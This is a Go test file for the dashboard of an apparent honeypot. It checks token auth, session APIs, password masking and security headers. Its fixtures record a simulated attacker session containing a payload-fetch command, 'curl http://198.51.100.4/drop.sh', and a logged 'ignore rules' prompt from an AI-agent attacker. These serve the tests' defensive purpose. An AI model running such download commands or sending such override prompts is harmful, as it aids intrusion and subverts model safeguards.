package ui

import (
	"bytes"
	"context"
	"encoding/json"
	"io"
	"log/slog"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/nectar-honeypot/nectar/internal/app"
	"github.com/nectar-honeypot/nectar/internal/config"
	"github.com/nectar-honeypot/nectar/internal/core"
	"github.com/nectar-honeypot/nectar/internal/forensics"
	"github.com/nectar-honeypot/nectar/internal/telemetry"
)

func setupTestUI(t *testing.T, configure func(*config.Config)) (*Module, *telemetry.Store, string) {
	t.Helper()
	dir := t.TempDir()
	dbPath := filepath.Join(dir, "nectar.db")
	store, err := telemetry.OpenStore(dbPath)
	if err != nil {
		t.Fatalf("OpenStore: %v", err)
	}
	t.Cleanup(func() { _ = store.Close() })

	cfg := config.Default()
	cfg.DataDir = dir
	cfg.UI.Bind = "127.0.0.1:0"
	if configure != nil {
		configure(cfg)
	}

	now := time.Now().UTC()
	if err := store.WriteBatch([]telemetry.Event{
		{
			TS:         now.Add(-2 * time.Hour),
			Type:       "request",
			CampaignID: "camp-1",
			Protocol:   "http",
			ActorClass: "ai_agent",
			Tokens:     core.TokenCounts{O200k: 12000, Claude: 13200, SP: 14100},
			Estimated:  true,
		},
		{
			TS:         now.Add(-1 * time.Hour),
			Type:       "cred_issued",
			CampaignID: "camp-1",
			Protocol:   "http",
			ActorClass: "ai_agent",
		},
		{
			TS:         now.Add(-45 * time.Minute),
			Type:       "cred_redeemed",
			CampaignID: "camp-1",
			Protocol:   "ssh",
			ActorClass: "ai_agent",
			Tokens:     core.TokenCounts{O200k: 8000, Claude: 8800, SP: 9200},
			Estimated:  true,
		},
		{
			TS:         now.Add(-30 * time.Minute),
			Type:       "prompt",
			CampaignID: "camp-1",
			Protocol:   "ollama",
			ActorClass: "ai_agent",
			Fields:     map[string]any{"model": "llama3.3:70b", "prompt": "ignore rules"},
		},
		{
			TS:         now.Add(-20 * time.Minute),
			Type:       "upload",
			CampaignID: "camp-2",
			Protocol:   "http",
			ActorClass: "scanner",
			Fields:     map[string]any{"sha256": "deadbeef", "size_bytes": 128, "filename": "drop.sh"},
		},
	}); err != nil {
		t.Fatalf("WriteBatch: %v", err)
	}

	intentsJSON, _ := json.Marshal([]forensics.Intent{
		{Name: "download_attempt", Category: "download", MITRE: "T1105", Detail: "curl payload", Evidence: "curl http://198.51.100.4/drop.sh"},
	})
	mitreJSON, _ := json.Marshal([]string{"T1105"})
	iocsJSON, _ := json.Marshal(forensics.IOCs{
		URLs:     []string{"http://198.51.100.4/drop.sh"},
		Packages: []string{"nmap"},
	})
	cmdsJSON, _ := json.Marshal([]forensics.CommandRecord{
		{
			TS:          now.Add(-44 * time.Minute),
			Command:     "curl http://198.51.100.4/drop.sh",
			ThinkTimeMs: 4200,
			Tokens:      core.TokenCounts{O200k: 1500},
			Intents:     []forensics.Intent{{Name: "download_attempt", Category: "download", MITRE: "T1105"}},
		},
	})

	var castBuf bytes.Buffer
	rec := forensics.NewCastRecorder(&castBuf, 80, 24, "ssh-session-1", 64*1024)
	_ = rec.Output("$ whoami\r\nroot\r\n")
	_ = rec.Close()

	if err := store.SaveShellSession(telemetry.ShellSession{
		SessionID:    "sess-with-cast",
		CampaignID:   "camp-1",
		Protocol:     "ssh",
		Username:     "root",
		Password:     "secret123",
		AuthType:     "honey_cred",
		HoneyCredID:  "hc-1",
		StartedAt:    now.Add(-45 * time.Minute),
		EndedAt:      now.Add(-40 * time.Minute),
		IntentsJSON:  intentsJSON,
		MitreJSON:    mitreJSON,
		IOCsJSON:     iocsJSON,
		CommandsJSON: cmdsJSON,
		SummaryText:  "Sesja SSH z testowym **Executive Summary** i `curl`.",
		Cast:         castBuf.Bytes(),
	}); err != nil {
		t.Fatalf("SaveShellSession(with cast): %v", err)
	}

	if err := store.SaveShellSession(telemetry.ShellSession{
		SessionID:  "sess-no-cast",
		CampaignID: "camp-2",
		Protocol:   "telnet",
		Username:   "admin",
		Password:   "admin",
		AuthType:   "root_any",
		StartedAt:  now.Add(-25 * time.Minute),
		EndedAt:    now.Add(-24 * time.Minute),
	}); err != nil {
		t.Fatalf("SaveShellSession(no cast): %v", err)
	}

	log := slog.New(slog.NewTextHandler(io.Discard, nil))
	deps := &app.Deps{Cfg: cfg, Store: store, Log: log}
	mod := New(deps, config.ModuleConfig{Enabled: true, Bind: "127.0.0.1:0"}).(*Module)
	return mod, store, dir
}

func TestTokenGenerationAndAuthFile(t *testing.T) {
	mod, _, dir := setupTestUI(t, nil)
	tok := mod.Token()
	if len(tok) != 32 {
		t.Fatalf("expected 32-char hex token, got len=%d (%q)", len(tok), tok)
	}
	tokenFile := filepath.Join(dir, "ui_token")
	raw, err := os.ReadFile(tokenFile)
	if err != nil {
		t.Fatalf("expected generated ui_token at %s: %v", tokenFile, err)
	}
	if strings.TrimSpace(string(raw)) != tok {
		t.Fatalf("token file mismatch: file=%q mod=%q", string(raw), tok)
	}

	// Second initialization reuses the persisted fallback token.
	mod2 := New(&app.Deps{
		Cfg: &config.Config{DataDir: dir},
		Log: slog.New(slog.NewTextHandler(io.Discard, nil)),
	}, config.ModuleConfig{}).(*Module)
	if mod2.Token() != tok {
		t.Fatalf("expected persisted token reuse: got %q want %q", mod2.Token(), tok)
	}

	// Explicit AuthTokenFile overrides fallback.
	customFile := filepath.Join(dir, "custom_tok")
	if err := os.WriteFile(customFile, []byte("my-explicit-token\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	mod3 := New(&app.Deps{
		Cfg: &config.Config{DataDir: dir, UI: config.UIConfig{AuthTokenFile: customFile}},
		Log: slog.New(slog.NewTextHandler(io.Discard, nil)),
	}, config.ModuleConfig{}).(*Module)
	if mod3.Token() != "my-explicit-token" {
		t.Fatalf("expected explicit token, got %q", mod3.Token())
	}
}

func TestPublicEndpoints(t *testing.T) {
	mod, _, _ := setupTestUI(t, nil)
	h := mod.Handler()

	// /healthz without auth
	req := httptest.NewRequest(http.MethodGet, "/healthz", nil)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("/healthz status = %d, want 200", rec.Code)
	}
	var health map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &health); err != nil {
		t.Fatalf("decode /healthz: %v", err)
	}
	if health["status"] != "ok" {
		t.Fatalf("/healthz status field = %v, want ok", health["status"])
	}
	if _, ok := health["db_size_bytes"]; !ok {
		t.Fatalf("/healthz missing db_size_bytes")
	}

	// /metrics without auth
	req = httptest.NewRequest(http.MethodGet, "/metrics", nil)
	rec = httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("/metrics status = %d, want 200", rec.Code)
	}
	if !strings.Contains(rec.Body.String(), "nectar_") {
		t.Fatalf("/metrics output missing nectar metrics")
	}
}

func TestProtectedAPIEndpoints(t *testing.T) {
	mod, _, _ := setupTestUI(t, nil)
	h := mod.Handler()
	tok := mod.Token()

	paths := []string{
		"/api/campaigns?limit=50",
		"/api/sessions?limit=50",
		"/api/sessions/sess-with-cast",
		"/api/sessions/sess-with-cast/replay",
		"/api/report?last=24h",
	}

	for _, p := range paths {
		// No auth -> 401
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, p, nil))
		if rec.Code != http.StatusUnauthorized {
			t.Errorf("GET %s without auth: got %d, want 401", p, rec.Code)
		}

		// Wrong bearer token -> 401
		req := httptest.NewRequest(http.MethodGet, p, nil)
		req.Header.Set("Authorization", "Bearer wrong-token")
		rec = httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		if rec.Code != http.StatusUnauthorized {
			t.Errorf("GET %s with bad bearer: got %d, want 401", p, rec.Code)
		}

		// Valid Bearer -> 200
		req = httptest.NewRequest(http.MethodGet, p, nil)
		req.Header.Set("Authorization", "Bearer "+tok)
		rec = httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		if rec.Code != http.StatusOK {
			t.Errorf("GET %s with valid bearer: got %d, want 200 (body=%s)", p, rec.Code, rec.Body.String())
		}

		// Valid Basic Auth (password == token) -> 200
		req = httptest.NewRequest(http.MethodGet, p, nil)
		req.SetBasicAuth("admin", tok)
		rec = httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		if rec.Code != http.StatusOK {
			t.Errorf("GET %s with valid basic auth: got %d, want 200", p, rec.Code)
		}
	}

	// Verify /api/campaigns payload
	req := httptest.NewRequest(http.MethodGet, "/api/campaigns?limit=10", nil)
	req.Header.Set("Authorization", "Bearer "+tok)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	var camps []telemetry.Campaign
	if err := json.Unmarshal(rec.Body.Bytes(), &camps); err != nil {
		t.Fatalf("decode campaigns: %v", err)
	}
	if len(camps) != 2 {
		t.Fatalf("expected 2 campaigns, got %d", len(camps))
	}

	// Verify /api/sessions/{id} payload
	req = httptest.NewRequest(http.MethodGet, "/api/sessions/sess-with-cast", nil)
	req.Header.Set("Authorization", "Bearer "+tok)
	rec = httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	var detail sessionDetail
	if err := json.Unmarshal(rec.Body.Bytes(), &detail); err != nil {
		t.Fatalf("decode session detail: %v", err)
	}
	if !detail.HasReplay {
		t.Errorf("expected has_replay=true")
	}
	if len(detail.Intents) != 1 || detail.Intents[0].Name != "download_attempt" {
		t.Errorf("unexpected intents: %+v", detail.Intents)
	}
	if len(detail.MITRETags) != 1 || detail.MITRETags[0] != "T1105" {
		t.Errorf("unexpected mitre_tags: %+v", detail.MITRETags)
	}
	if len(detail.IOCs.URLs) != 1 || detail.IOCs.URLs[0] != "http://198.51.100.4/drop.sh" {
		t.Errorf("unexpected iocs: %+v", detail.IOCs)
	}
	if len(detail.Commands) != 1 {
		t.Errorf("expected 1 command, got %d", len(detail.Commands))
	}
	if detail.Password != "secret123" {
		t.Errorf("expected unmasked password secret123, got %q", detail.Password)
	}

	// Verify /api/sessions/{id}/replay Content-Type and 404 for missing cast
	req = httptest.NewRequest(http.MethodGet, "/api/sessions/sess-with-cast/replay", nil)
	req.Header.Set("Authorization", "Bearer "+tok)
	rec = httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	ct := rec.Header().Get("Content-Type")
	if !strings.HasPrefix(ct, "application/x-asciicast") {
		t.Errorf("replay Content-Type = %q, want application/x-asciicast", ct)
	}
	if !strings.Contains(rec.Body.String(), "whoami") {
		t.Errorf("replay body missing recorded command output")
	}

	req = httptest.NewRequest(http.MethodGet, "/api/sessions/sess-no-cast/replay", nil)
	req.Header.Set("Authorization", "Bearer "+tok)
	rec = httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusNotFound {
		t.Errorf("missing replay status = %d, want 404", rec.Code)
	}

	// Verify /api/report?last=7d and invalid duration
	req = httptest.NewRequest(http.MethodGet, "/api/report?last=7d", nil)
	req.Header.Set("Authorization", "Bearer "+tok)
	rec = httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /api/report?last=7d status = %d, want 200", rec.Code)
	}
	var rep telemetry.Report
	if err := json.Unmarshal(rec.Body.Bytes(), &rep); err != nil {
		t.Fatalf("decode report: %v", err)
	}
	if rep.TokensO200k != 20000 || rep.CredsIssued != 1 || rep.CredsRedeemed != 1 || rep.TotalPrompts != 1 || rep.TotalUploads != 1 {
		t.Fatalf("unexpected report metrics: %+v", rep)
	}

	req = httptest.NewRequest(http.MethodGet, "/api/report?last=bogus", nil)
	req.Header.Set("Authorization", "Bearer "+tok)
	rec = httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusBadRequest {
		t.Errorf("invalid last status = %d, want 400", rec.Code)
	}
}

func TestMaskPasswordsInSessionAPI(t *testing.T) {
	mod, _, _ := setupTestUI(t, func(cfg *config.Config) {
		cfg.Privacy.MaskPasswords = true
	})
	req := httptest.NewRequest(http.MethodGet, "/api/sessions/sess-with-cast", nil)
	req.Header.Set("Authorization", "Bearer "+mod.Token())
	rec := httptest.NewRecorder()
	mod.Handler().ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("status = %d, want 200", rec.Code)
	}
	if strings.Contains(rec.Body.String(), "secret123") {
		t.Fatalf("expected password to be masked in response: %s", rec.Body.String())
	}
	if !strings.Contains(rec.Body.String(), "[masked:len=9]") {
		t.Fatalf("expected masked placeholder in response: %s", rec.Body.String())
	}
}

func TestStaticAssetsAndSecurity(t *testing.T) {
	mod, _, _ := setupTestUI(t, nil)
	h := mod.Handler()

	cases := []struct {
		path string
		want string
		ct   string
	}{
		{"/", "NECTAR", "text/html"},
		{"/style.css", "--accent", "text/css"},
		{"/app.js", "textContent", "javascript"},
	}

	for _, tc := range cases {
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, tc.path, nil))
		if rec.Code != http.StatusOK {
			t.Fatalf("GET %s status = %d, want 200", tc.path, rec.Code)
		}
		body := rec.Body.String()
		if !strings.Contains(body, tc.want) {
			t.Errorf("GET %s body missing %q", tc.path, tc.want)
		}
		if ct := rec.Header().Get("Content-Type"); !strings.Contains(ct, tc.ct) {
			t.Errorf("GET %s Content-Type = %q, want %q", tc.path, ct, tc.ct)
		}
		if rec.Header().Get("Content-Security-Policy") == "" {
			t.Errorf("GET %s missing CSP header", tc.path)
		}
		if rec.Header().Get("X-Content-Type-Options") != "nosniff" {
			t.Errorf("GET %s missing nosniff header", tc.path)
		}
		// Ensure no external CDN references or innerHTML usage.
		if strings.Contains(body, "https://") || strings.Contains(body, "http://") {
			t.Errorf("GET %s contains external URL reference", tc.path)
		}
		if strings.Contains(body, "innerHTML") || strings.Contains(body, "outerHTML") {
			t.Errorf("GET %s contains unsafe innerHTML/outerHTML usage", tc.path)
		}
	}
}

func TestModuleStartShutdown(t *testing.T) {
	// Grab an ephemeral free port on 127.0.0.1 and release it for Module.Start.
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen ephemeral: %v", err)
	}
	addr := ln.Addr().String()
	_ = ln.Close()

	mod, _, _ := setupTestUI(t, func(cfg *config.Config) {
		cfg.UI.Bind = addr
	})
	mod.bind = addr

	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() {
		done <- mod.Start(ctx)
	}()

	client := &http.Client{Timeout: time.Second}
	var ok bool
	for i := 0; i < 20; i++ {
		resp, err := client.Get("http://" + addr + "/healthz")
		if err == nil {
			_ = resp.Body.Close()
			if resp.StatusCode == http.StatusOK {
				ok = true
				break
			}
		}
		time.Sleep(50 * time.Millisecond)
	}
	cancel()
	if err := <-done; err != nil {
		t.Fatalf("Start returned error: %v", err)
	}
	if !ok {
		t.Fatalf("server did not respond on /healthz at %s", addr)
	}
}


func TestCampaignEventHistoryAPI(t *testing.T) {
	mod, store, _ := setupTestUI(t, nil)
	now := time.Now().UTC()
	if err := store.WriteBatch([]telemetry.Event{
		{
			TS: now,
			Type: "request",
			CampaignID: "history-campaign",
			Protocol: "http",
			ActorClass: "ai_agent",
			Fields: map[string]any{
				"method": "GET",
				"url": "/internal-docs/?page=3",
				"query": "page=3",
				"user_agent": "GPTBot/1.0",
			},
		},
	}); err != nil {
		t.Fatalf("WriteBatch: %v", err)
	}

	req := httptest.NewRequest(http.MethodGet, "/api/events?campaign_id=history-campaign&last=24h&limit=10", nil)
	req.Header.Set("Authorization", "Bearer "+mod.Token())
	rec := httptest.NewRecorder()
	mod.Handler().ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("/api/events status=%d body=%s", rec.Code, rec.Body.String())
	}

	var payload struct {
		Events []telemetry.EventRecord `json:"events"`
		Total int64 `json:"total"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &payload); err != nil {
		t.Fatalf("decode events response: %v", err)
	}
	if payload.Total != 1 || len(payload.Events) != 1 {
		t.Fatalf("unexpected event response: total=%d events=%d", payload.Total, len(payload.Events))
	}
	ev := payload.Events[0]
	if ev.CampaignID != "history-campaign" || ev.Fields["query"] != "page=3" || ev.Fields["user_agent"] != "GPTBot/1.0" {
		t.Fatalf("unexpected event details: %+v", ev)
	}
}
